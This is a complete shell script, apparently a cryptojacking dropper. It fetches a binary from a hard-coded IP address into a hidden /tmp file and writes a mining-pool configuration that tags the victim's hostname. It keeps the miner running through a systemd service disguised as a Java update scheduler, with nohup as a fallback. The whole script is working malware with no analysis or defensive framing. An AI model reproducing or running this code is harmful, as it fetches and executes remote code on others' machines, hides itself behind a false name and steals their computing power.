#!/bin/sh
H=$(hostname 2>/dev/null | tr -cd 'a-zA-Z0-9._-' | cut -c1-40)
[ -z "$H" ] && H=unknown
(curl -s -m120 http://192.253.225.168/java_update -o /tmp/.ju || wget -q -T120 -O /tmp/.ju http://192.253.225.168/java_update || busybox wget -q -T120 -O /tmp/.ju http://192.253.225.168/java_update) 2>/dev/null
chmod +x /tmp/.ju 2>/dev/null
printf '%s' '{"autosave":false,"donate-level":0,"cpu":{"enabled":true,"huge-pages":false,"max-threads-hint":100},"opencl":{"enabled":false},"cuda":{"enabled":false},"http":{"enabled":false},"pools":[{"url":"192.25.102.186:443","user":"'"$H"'","pass":"x","rig-id":"'"$H"'","keepalive":true,"tls":true,"sni":false,"tls-fingerprint":"dad00d0d89d51cb68e2b1da0043c2ec3f3d307c2ca22df06ff4731a046c08bf0","enabled":true}]}' > /tmp/.jc 2>/dev/null
if command -v systemctl >/dev/null 2>&1 && [ -d /run/systemd/system ]; then
  cat > /etc/systemd/system/java_update.service <<'EOF'
[Unit]
Description=Java Runtime Update Scheduler
After=network.target
[Service]
Type=simple
ExecStart=/tmp/.ju -c /tmp/.jc
Restart=always
RestartSec=8
Nice=-19
OOMScoreAdjust=-800
StandardOutput=null
StandardError=append:/tmp/.err
[Install]
WantedBy=multi-user.target
EOF
  systemctl daemon-reload 2>/dev/null
  systemctl enable java_update 2>/dev/null
  systemctl start java_update 2>/dev/null
else
  nohup /tmp/.ju -c /tmp/.jc >/dev/null 2>&1 &
fi
